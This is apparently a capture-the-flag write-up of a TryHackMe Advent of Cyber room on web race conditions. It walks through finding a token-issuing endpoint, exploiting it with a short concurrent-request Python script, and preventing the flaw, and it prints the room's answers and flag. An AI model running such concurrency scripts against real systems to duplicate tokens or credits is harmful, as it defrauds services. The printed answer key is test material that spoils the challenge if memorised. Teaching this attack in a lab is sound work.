# 🍪 Last Cookie Standing

**Advent of Cyber 2026 · Day 12 · TryHackMe**

![Last Cookie Standing room banner](https://github.com/user-attachments/assets/188be371-4a7a-4e67-b26b-2f611505661c)

| | |
|---|---|
| **Platform** | TryHackMe |
| **Event** | Advent of Cyber 2026 (Day 12) |
| **Room** | https://tryhackme.com/room/raceconditions-aoc2026-k7m4qz9x2p |
| **Category** | Web security · Race conditions |
| **Tools** | Web browser, Python (`requests`, `concurrent.futures`) |
| **Tasks covered** | Task 1 (Introduction), Task 2 (Race Conditions), Task 3 (Race Is Over) |

## 📖 Overview

![McSkidy's SOC Hall](https://github.com/user-attachments/assets/d60a4445-b63d-48a4-a7d4-dba51e32ead4)

McSkidy's Christmas season is not going as planned. The streets are quiet, the SOC Hall glows in the darkness, and suspicious web traffic moves across the town like footprints in fresh snow. At first the attacks seemed random: hidden pages, broken access controls, suspicious login attempts. As more alerts arrive, a pattern emerges. **The GET Bandits** are working through Wareville's web applications endpoint by endpoint.

![Wareville Incident Review Portal](https://github.com/user-attachments/assets/67572538-2a58-4d6e-b262-8d05e0c948fb)

The **Wareville Incident Review Portal** helps McSkidy review suspicious activity reports. Its AI-assisted incident reviewer classifies each report and recommends whether a temporary **investigation token** should be issued. Under normal conditions, each report should receive **only one token**.

The portal records show something unusual: a single report has generated **multiple valid tokens**. The Bandits did not bypass security checks. They exploited a **timing flaw** in the backend's token-generation process. This is a **race condition**: concurrent requests pass the same validation before the system updates its state, so an operation meant to happen once runs multiple times.

### 🎯 Learning objectives

- Explain how race conditions occur when concurrent requests access and modify the same backend state.
- Identify the sensitive web request responsible for issuing an investigation token.
- Use a Python script to test an endpoint with concurrent requests and confirm vulnerable behaviour.

### 🔌 Connecting to the machine

Review the questions in the connection card, then start the machine and open the portal from the AttackBox browser.

![Connection card](https://github.com/user-attachments/assets/d4fedb3e-66f4-4d5f-a345-c3a9193b7d66)

## 🗄️ Task 2 · Race Conditions

### The last cookie

McSkidy has baked one final Christmas cookie and left it in the SOC Hall. Two elves try to claim it almost at the same time. Each request first checks whether the cookie is still available, and because the system has not yet recorded the first claim, **both checks return yes**. Both elves are told they claimed the same cookie, even though only one exists.

![Two elves, one cookie](https://github.com/user-attachments/assets/ca0a8073-82d6-4f2d-bc42-c0ca2a5b79b7)

> [!NOTE]
> A **race condition** happens when multiple requests interact with the same resource before the application finishes updating its state. In a web app this usually means *check if allowed → act → record the change*. Each step looks correct alone, but the timing between them lets an action that should happen once occur multiple times.

### The vulnerable logic

The portal's backend follows a similar sequence:

```text
1. Check whether the report already has an investigation token.
2. Generate the investigation token.
3. Mark the report as processed.
```

The GET Bandits are **not** manipulating the AI-assisted reviewer. The classifier only recommends whether a token should be issued, while the backend controls token creation. Multiple requests can pass step 1 **before** step 3 runs, so more than one token gets generated.

### Attack path

```mermaid
flowchart LR
    A["📄 High-risk report<br/>Report 12"] --> B["🖱️ Issue token once<br/>1 token, second click rejected"]
    B --> C["🔍 Find sensitive request<br/>POST /api/reports/12/issue-token"]
    C --> D["⚡ Send 10 concurrent requests<br/>race.py"]
    D --> E["🪙 Several requests pass the check<br/>before the state update"]
    E --> F["🚩 Multiple tokens, flag"]
```

### Step 1 · Normal behaviour

Open the portal at `http://MACHINE_IP/` in the AttackBox browser. It shows a suspicious report classified by the AI reviewer:

```text
Risk level: High
Recommendation: Issue investigation token
Reason: Multiple failed login attempts from an unknown IP were detected during the Christmas outage.
```

The recommendation is advisory; the backend still decides whether a token can be created. Click **Issue Investigation Token** once:

```text
Before: Token issued: No
After:  Token issued: Yes
```

Click it again. The backend **rejects** the second attempt because the report already has a token, so duplicates are prevented when requests are processed one at a time.

Click **Reset Lab** to restore the report to its initial state before continuing.

### Step 2 · Find the sensitive request

Clicking the button sends this request to the backend:

```http
POST /api/reports/12/issue-token
```

| Part | Meaning |
|---|---|
| `POST` | Tells the server to perform an action that may change application data |
| `/api/reports/12/issue-token` | The token-generation endpoint |
| `12` | The ID of the report being processed |
| Response | Contains the newly generated investigation token |

Before the request the report has no token. After it, the report should have **exactly one** token and be marked as processed.

### Step 3 · Send concurrent requests

Instead of clicking repeatedly, send ten requests at once with a Python script (`race.py`) from the AttackBox:

```python
import concurrent.futures
import requests

URL = "http://MACHINE_IP/api/reports/12/issue-token"

def issue_token():
    response = requests.post(URL)
    return response.json()

with concurrent.futures.ThreadPoolExecutor(max_workers=10) as executor:
    results = list(executor.map(lambda _: issue_token(), range(10)))

for result in results:
    print(result)
```

The script sends ten requests concurrently, trying to trigger token generation before the backend updates the report state.

```bash
python3 race.py
```

![Running race.py](https://github.com/user-attachments/assets/c7b06b9e-52b3-4a79-83ca-56d2b5c8cbea)

Return to the portal, refresh the report, and inspect the **Token History** table. The flag appears once multiple tokens exist.

![Flag after refreshing the portal](https://github.com/user-attachments/assets/31237853-a478-40a5-af96-a0b6005d3c19)

### Step 4 · What happened?

| | Behaviour |
|---|---|
| **Expected** | Only one request generates a token. Once the report is processed, later attempts are rejected. The rule: *one report can have only one valid investigation token.* |
| **Actual** | Multiple requests passed the initial validation **before** the report state was updated, so several valid tokens were generated for the same report. |

![Token History with multiple tokens](https://github.com/user-attachments/assets/a35961c3-9fc7-499f-a6fc-c0f4c6994dc8)

The AI reviewer gave its recommendation as intended. The application failed to **enforce** the one-token-per-report rule.

![Race condition timeline](https://github.com/user-attachments/assets/0a3dd942-73fd-4d60-a737-480013631d1e)

### ✅ Questions and answers

| # | Question | Answer |
|---|---|---|
| 1 | What type of vulnerability can happen when multiple requests interact with the same resource at nearly the same time? | `race condition` |
| 2 | What makes a race condition possible when several requests reach the same resource before the backend updates its state? | `timing` |
| 3 | How many investigation tokens should one report generate? | `one` |
| 4 | What HTTP method is used to issue the token? | `POST` |
| 5 | Is the AI classifier the root cause of this vulnerability (yea/nay)? | `nay` |
| 6 | What flag is revealed after you generate multiple investigation tokens for the same report? | `THM{one_token_too_many}` |

**Q6 method:** run the exploit with `python3 race.py`, then refresh the portal page to reveal the flag.

## 🏁 Task 3 · Race Is Over

McSkidy uncovered the GET Bandits' trick: a race condition in the portal's backend that allowed multiple investigation tokens to be issued for a single report.

> [!IMPORTANT]
> **Key takeaway:** AI can *recommend* an action, but the backend must **enforce** security rules consistently, even when multiple requests arrive simultaneously.

## 🔑 Key findings

| Finding | Detail |
|---|---|
| Race condition in token generation | Check, generate and mark-processed are not one atomic operation |
| Sensitive endpoint | `POST /api/reports/12/issue-token` |
| Rule violated | One report should have only one valid investigation token |
| Not the AI's fault | The classifier only advises; the backend failed to enforce the rule |
| Impact | Multiple valid tokens issued for a single report, revealing the flag |

## 🛡️ Preventation

The backend must guarantee one token per report even under concurrent requests:

- **Atomic operations.** Treat validation and the state change as a single indivisible step so no other request can slip in between.
- **Database locking.** Stop multiple requests from processing the same report at the same time.
- **Transactions and uniqueness constraints.** Keep records consistent and enforce one-token-per-report at the database level.
- **Idempotency controls.** Make repeated requests for the same logical operation produce no extra tokens.

## 🧠 Lessons learned

- A **race condition** is a **timing** flaw: concurrent requests pass the same check before the state is updated.
- Each step can look correct on its own while the **gap between steps** is the vulnerability.
- Sequential testing (clicking twice) can look safe, so test with **concurrent requests**.
- Don't blame the AI: it recommends, the **backend enforces**.
- Fix it with **atomic operations, locking, constraints and idempotency**.

## 🚀 What's next

- **Web Application Basics:** strengthen your understanding of HTTP requests and web applications.
- **OWASP Juice Shop:** practise exploiting common web application vulnerabilities.

⬅️ [Day 11 · Say the Magic Words](https://github.com/muhammadzaid2009-sudo/Write-Ups/blob/main/TryHackMe/Advent-Of-Cyber-2026/Day-11-Say-the-Magic-Words.md)

Educational write-up based on an authorized TryHackMe room. Only test systems you own or have explicit permission to assess.
